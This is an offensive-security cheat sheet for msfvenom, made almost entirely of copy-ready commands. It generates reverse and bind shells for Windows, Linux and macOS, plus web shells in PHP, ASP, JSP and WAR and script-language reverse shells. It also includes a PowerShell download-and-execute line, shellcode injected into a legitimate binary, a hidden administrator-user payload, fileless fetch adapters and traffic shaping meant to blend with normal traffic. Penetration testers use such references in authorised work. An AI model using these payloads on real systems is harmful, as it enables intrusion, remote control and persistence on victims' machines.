# msfvenom Field Playbook

## Core syntax

**When to use:** Whenever you need to generate a stager/stageless payload for a target OS, language runtime, or download adapter.

1. Build the payload:
   ```
   msfvenom -p <PAYLOAD> -e <ENCODER> -f <FORMAT> -i <ITERATIONS> LHOST=<IP> LPORT=<PORT>
   ```
2. Constrain architecture and target platform explicitly when the payload name is ambiguous:
   ```
   msfvenom -a x86 --platform Windows -p <PAYLOAD> ...
   ```
3. Verify the module and its options exist before relying on them:
   ```
   msfvenom -p <PAYLOAD> --list-options
   ```
4. Write output to a file (`-o file`) or redirect stdout; never assume a default extension.

Precondition: Metasploit Framework installed locally (`msfvenom` on `PATH`).

## Module discovery

**When to use:** Payload or encoder name unknown, or you need to confirm an adapter path exists in this install.

| Goal | Command |
|---|---|
| List all payloads | `msfvenom -l payloads` |
| List all encoders | `msfvenom -l encoders` |
| Inspect a payload's options | `msfvenom -p <PAYLOAD> --list-options` |

## Encoder and bad-character control

**When to use:** The target has constrained input (no null bytes, no CRLF), or the payload must fit a fixed-size buffer.

1. Set bad characters explicitly:
   ```
   -b "\x00\x0a\x0d"
   ```
2. Select an encoder and iteration count:
   ```
   -e x86/shikata_ga_nai -i 5
   ```
3. Control post-execution behaviour and privilege:
   ```
   EXITFUNC=thread
   PrependSetuid=True
   ```
4. Confirm output is clean of the forbidden bytes before delivery:
   ```
   msfvenom -p windows/meterpreter/reverse_tcp -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o encoded.exe
   xxd encoded.exe | grep -i "00 0a 0d" | head
   ```

Precondition: encoder is architecture-matched (`x86/...` encoders on 32-bit, `x64/...` on 64-bit).

> Encoders are for bad-character avoidance, not antivirus evasion. Chained iterations reduce reliability and do not reliably bypass detection.

## Staged vs stageless (and HTTP(S) traffic shaping)

**When to use:** You need the *first* network request to blend with normal traffic, or you must control URI, headers, and user agent.

Precondition: Metasploit **6.5+** for `MALLEABLEC2`; a local malleable C2 profile file readable by both msfvenom and the handler.

1. Generate the payload with the profile:
   ```
   msfvenom -p windows/x64/meterpreter_reverse_https \
   LHOST=10.10.10.10 LPORT=443 MALLEABLEC2=/opt/profiles/web.profile \
   -f exe -o reverse_https.exe
   ```
2. Configure the handler with identical payload and profile path:
   ```
   use exploit/multi/handler
   set payload windows/x64/meterpreter_reverse_https
   set LHOST 10.10.10.10
   set LPORT 443
   set MALLEABLEC2 /opt/profiles/web.profile
   run
   ```
3. Prefer a stageless payload (`windows/x64/meterpreter_reverse_https`) when the *initial* request must also match the profile. A staged payload's stage-retrieval request is **not** shaped.

Only profile blocks marked as implemented alter traffic; unsupported blocks parse without effect. Verify by comparing the emitted request against the profile.

## Windows payloads

**When to use:** Target is Windows; you need a Meterpreter session, a plain shell, a bind shell, or a one-shot command.

| Goal | Command |
|---|---|
| Meterpreter reverse TCP | `msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe > reverse.exe` |
| CMD shell reverse TCP | `msfvenom -p windows/shell/reverse_tcp LHOST=<IP> LPORT=<PORT> -f exe > prompt.exe` |
| Bind shell | `msfvenom -p windows/meterpreter/bind_tcp RHOST=<IP> LPORT=<PORT> -f exe > bind.exe` |
| Add local user | `msfvenom -p windows/adduser USER=attacker PASS='attacker@123' -f exe > adduser.exe` |
| Execute a command | `msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe` |

1. Download-and-execute variant:
   ```
   msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
   ```
2. Embed the shellcode inside a signed/legitimate binary:
   ```
   msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
   ```

## Linux payloads

**When to use:** Target is Linux ELF; you need a Meterpreter session or a raw shell.

| Goal | Command |
|---|---|
| x86 Meterpreter reverse | `msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf > reverse.elf` |
| x64 raw shell reverse | `msfvenom -p linux/x64/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf > shell.elf` |
| x86 Meterpreter bind | `msfvenom -p linux/x86/meterpreter/bind_tcp RHOST=<IP> LPORT=<PORT> -f elf > bind.elf` |

1. Solaris target:
   ```
   msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
   ```

Match payload architecture to the target kernel/ABI; a 32-bit ELF on a 64-bit-only target will not execute.

## macOS payloads

**When to use:** Target is macOS (Intel). Apple Silicon requires an arm64 payload.

| Goal | Command |
|---|---|
| Reverse shell | `msfvenom -p osx/x86/shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f macho > reverse.macho` |
| Bind shell | `msfvenom -p osx/x86/shell_bind_tcp RHOST=<IP> LPORT=<PORT> -f macho > bind.macho` |

## Web-application payloads

**When to use:** You have file-write or upload access on a web server and want a script the web server will execute.

1. PHP reverse shell:
   ```
   msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > shell.php
   ```
   On macOS, copy it to the clipboard and append the `<?php` opener when the raw output omits it:
   ```
   cat shell.php | pbcopy && echo '<?php ' | pbpaste >> shell.php
   ```
2. ASP / ASPX:
   ```
   msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -f asp > reverse.asp
   msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT=<PORT> -f aspx > reverse.aspx
   ```
3. JSP:
   ```
   msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw > reverse.jsp
   ```
4. WAR (drop into the webapp, then hit the context path):
   ```
   msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f war > reverse.war
   ```
5. Node.js:
   ```
   msfvenom -p nodejs/shell_reverse_tcp LHOST=<IP> LPORT=<PORT>
   ```

## Script-language payloads

**When to use:** The target has a scripting interpreter but you cannot drop a binary (filtered extensions, noexec mount, Windows Defender on `.exe`).

| Language | Command |
|---|---|
| Perl | `msfvenom -p cmd/unix/reverse_perl LHOST=<IP> LPORT=<PORT> -f raw > reverse.pl` |
| Python | `msfvenom -p cmd/unix/reverse_python LHOST=<IP> LPORT=<PORT> -f raw > reverse.py` |
| Bash | `msfvenom -p cmd/unix/reverse_bash LHOST=<IP> LPORT=<PORT> -f raw > shell.sh` |

Run with the matching interpreter (`perl reverse.pl`, `python3 reverse.py`, `bash shell.sh`).

## Fetch payloads (download-and-execute adapters)

**When to use:** You control a server the target can reach, and the target has `curl`, `wget`, `powershell`, `certutil`, or SMB/TFTP clients — but no upload channel.

Preconditions: target has the chosen downloader binary; firewall allows outbound to your server; adapter and downloader combination exists in your install (varies by platform — check `--list-options`).

Naming scheme: `cmd/<platform>/<fetch-protocol>/<served-payload>` (HTTP(S), SMB, TFTP adapters).

1. Generate the downloader command:
   ```
   msfvenom -p cmd/linux/http/x64/meterpreter/reverse_tcp \
   FETCH_COMMAND=WGET FETCH_SRVHOST=10.10.10.10 FETCH_SRVPORT=8080 \
   LHOST=10.10.10.10 LPORT=4444 -f raw
   ```
2. Start the matching handler (it serves the ELF *and* handles the session):
   ```
   use payload/cmd/linux/http/x64/meterpreter/reverse_tcp
   set FETCH_COMMAND WGET
   set FETCH_SRVHOST 10.10.10.10
   set FETCH_SRVPORT 8080
   set LHOST 10.10.10.10
   set LPORT 4444
   to_handler
   ```
3. Shorter HTTP(S) one-liner where supported:
   ```
   FETCH_PIPE=true
   ```
4. Fileless execution from an anonymous file descriptor (Linux only):
   ```
   FETCH_FILELESS=shell
   FETCH_FILELESS=shell-search
   FETCH_FILELESS=python3.8+
   ```
   Precondition: **Linux kernel 3.17+** for fileless modes.

Check exactly which options your adapter supports:
```
msfvenom -p cmd/linux/http/x64/meterpreter/reverse_tcp --list-options
```

## Output formats and delivery

**When to use:** Choosing `-f` based on how the file must be written, read, or executed.

| Format | Use |
|---|---|
| `-f exe` | Windows PE |
| `-f elf` | Linux ELF |
| `-f macho` | macOS Mach-O |
| `-f raw` | Script/raw source (Perl, Python, Bash, PHP, JSP) |
| `-f asp` / `-f aspx` | ASP.NET pages |
| `-f war` | Java web archive |
| `-f dll` | DLL for reflective/in-process loading |
| `-f powershell` | PowerShell one-liner |
| `-f c` / `-f csharp` | C/C# source for in-memory compilation |

## Operational checklist

1. Confirm target OS, architecture, and outbound connectivity before choosing a payload.
2. Pick staged (smaller, needs a second stage) or stageless (single artifact, larger) deliberately.
3. Generate with explicit `-a`/`--platform` whenever the payload name does not pin the arch.
4. Set `LHOST` to an address the target can actually reach; on a pivoted host, use the pivot's reachable IP.
5. Start the handler with the exact same payload name and options as the generated artifact.
6. Sanity-check the artifact: file type, size, bad characters, and that it is not corrupted by text-mode redirection on the host.
7. Keep `LHOST`/`LPORT` out of shared scripts — regenerate per engagement.
8. For HTTP(S) shaping, ensure msfvenom and the handler reference the *same* profile path.
